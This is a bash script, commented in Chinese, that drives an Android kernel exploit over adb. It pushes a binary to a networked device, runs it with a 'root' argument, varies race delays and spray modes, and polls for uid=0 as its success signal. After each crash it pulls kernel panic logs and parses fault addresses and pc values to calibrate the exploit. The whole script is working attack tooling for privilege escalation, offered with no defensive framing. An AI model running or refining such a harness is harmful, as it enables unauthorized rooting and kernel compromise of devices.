#!/bin/bash
# A598: 刷样本 + 每 4 次插一次"落点标定"(STAMP_PATTERN)，并在崩机后自动抓 KP 记录 fault/pc
#   判据: /data/local/tmp/gl_ev.bin 里出现 0x47530000 (uid=0)
#   标定: fault ≈ 0x51AD00xx ⇒ 反解 buf↔waiter 映射与实际走的分支
cd "$(dirname "$0")/../.." || exit 1
MAX=${1:-200}
DEV=192.168.31.142:5555
BIN=tmp/root/bin/glf.p115
EXP=62d186ce9067c922a42888e524678c35
LOG=tmp/root/cred_attempts.log
BASE="$(grep -oP 'ENVS="\K[^"]+' tmp/root/stage7.sh)"
DELAYS="500 300 700 500 400 900 500 250"
KPDIR=tmp/root/kp; mkdir -p $KPDIR

wait_dev() {
  local i U
  for i in $(seq 1 400); do
    adb connect $DEV >/dev/null 2>&1
    U=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null | tr -d '\r')
    if [ -n "$U" ] && [ "$U" -gt 20 ] 2>/dev/null; then echo "up=$U"; return 0; fi
    if ping -c1 -W2 192.168.31.142 >/dev/null 2>&1; then echo "boot"; else echo "ping-fail"; fi
    sleep 20
  done
  return 1
}

grab_kp() {
  local N f
  N=$(timeout 15 adb -s $DEV shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null | head -1' 2>/dev/null | tr -d '\r')
  [ -z "$N" ] && return 0
  timeout 120 adb -s $DEV pull "$N" $KPDIR/ >/dev/null 2>&1
  f=$(ls -t $KPDIR/*_KP.log.gz 2>/dev/null | head -1)
  [ -z "$f" ] && return 0
  python3 - "$f" >> $LOG <<'PY'
import sys,zipfile,re
z=zipfile.ZipFile(sys.argv[1]); t=max((z.read(x) for x in z.namelist()),key=len).decode('utf-8','replace')
t2=re.sub(r"<[0-9]+>\[\s*[\d.]+\]\s*","",t); t2=re.sub(r"\[\d+:\s*\S+:\d+\]","",t2)
m=re.search(r"virtual address ([0-9a-f]+)",t); fa=m.group(1) if m else "none"
i=t2.find("pc :")
print("KP %s fault=%s %s" % (sys.argv[1].split("/")[-1], fa, t2[i:i+34].replace("\n"," ") if i>0 else ""))
PY
}

for A in $(seq 1 "$MAX"); do
  echo "===== attempt $A $(date +%H:%M:%S) =====" | tee -a $LOG
  if ! wait_dev; then echo "device-not-back after long wait" | tee -a $LOG; sleep 60; continue; fi
  grab_kp   # ★A598: 抓上一轮崩溃留下的 KP（fault 值就是落点标定/崩溃点）

  IDX=$(( (A-1) % 8 )); TD=$(echo $DELAYS | cut -d' ' -f$((IDX+1)))
  MODE=cred; PAT=""
  if [ $(( A % 4 )) -eq 0 ]; then MODE=pattern; PAT="G12_STAMP_PATTERN=1"
  elif [ $(( A % 2 )) -eq 0 ]; then MODE=realcred; PAT="G12_CRED_REAL=1"; fi
  E="$BASE G12_MMAP_EV=1 G12_T2_DELAY=$TD $PAT"
  echo "mode=$MODE T2_DELAY=$TD $PAT" | tee -a $LOG

  M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null" | cut -d' ' -f1 | tr -d '\r')
  if [ "$M" != "$EXP" ]; then
    timeout 60 adb -s $DEV push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
    M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null" | cut -d' ' -f1 | tr -d '\r')
  fi
  echo "md5=$M" | tee -a $LOG
  [ "$M" != "$EXP" ] && { echo "push-failed" | tee -a $LOG; sleep 10; continue; }

  timeout 20 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null; rm -f /data/local/tmp/gl_ev.bin /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 25 adb -s $DEV shell "cd /data/local/tmp && $E nohup ./glfZ root >/dev/null 2>&1 &" >/dev/null 2>&1

  HIT=0; SAW=""
  for k in $(seq 1 22); do
    sleep 0.4
    R=$(timeout 6 adb -s $DEV shell 'od -A n -t x4 /data/local/tmp/gl_ev.bin 2>/dev/null | head -2 | tr -s " "' 2>/dev/null | tr -d '\r' | tr '\n' ' ')
    [ -z "$(echo "$R" | tr -d ' ')" ] && continue
    SAW="$R"
    case "$R" in *"47530000"*) HIT=1; break ;; esac
    if [ $(( A % 2 )) -eq 0 ] && [ $(( A % 4 )) -ne 0 ]; then
      PP=$(timeout 6 adb -s $DEV shell 'pidof glfZ' 2>/dev/null | tr -d '\r')
      if [ -n "$PP" ]; then
        UU=$(timeout 6 adb -s $DEV shell "grep -E '^Uid' /proc/$PP/status" 2>/dev/null | tr -d '\r')
        case "$UU" in *"0	0	0	0"*) echo "★★★[$k] /proc Uid=0 (real_cred): $UU" | tee -a $LOG; HIT=2; break ;; esac
      fi
    fi
  done
  echo "ev: ${SAW:-无}" | tee -a $LOG
  P=$(timeout 8 adb -s $DEV shell 'pidof glfZ' 2>/dev/null | tr -d '\r')
  [ -n "$P" ] && timeout 8 adb -s $DEV shell "grep -E '^(Name|Uid)' /proc/$P/status" 2>/dev/null | tr -d '\r' | tee -a $LOG
  echo "marks: $(timeout 10 adb -s $DEV shell 'tr "|" "\n" < /sdcard/gl_marks.txt 2>/dev/null | tail -3' 2>/dev/null | tr -d '\r' | tr '\n' ' ')" | tee -a $LOG

  if [ "$HIT" = "1" ] || [ "$HIT" = "2" ]; then
    echo "★★★ HIT($HIT) uid=0 (attempt $A mode=$MODE delay=$TD)" | tee -a $LOG
    timeout 20 adb -s $DEV shell 'cat /proc/$(pidof glfZ)/status 2>/dev/null | head -8' > tmp/root/HIT_proc_$A.txt 2>&1
    exit 0
  fi
  timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null' >/dev/null 2>&1
  if ! ping -c1 -W2 192.168.31.142 >/dev/null 2>&1; then
    echo "device died during run — collecting KP next round" | tee -a $LOG
  fi
done
echo "attempts exhausted without hit" | tee -a $LOG
exit 1
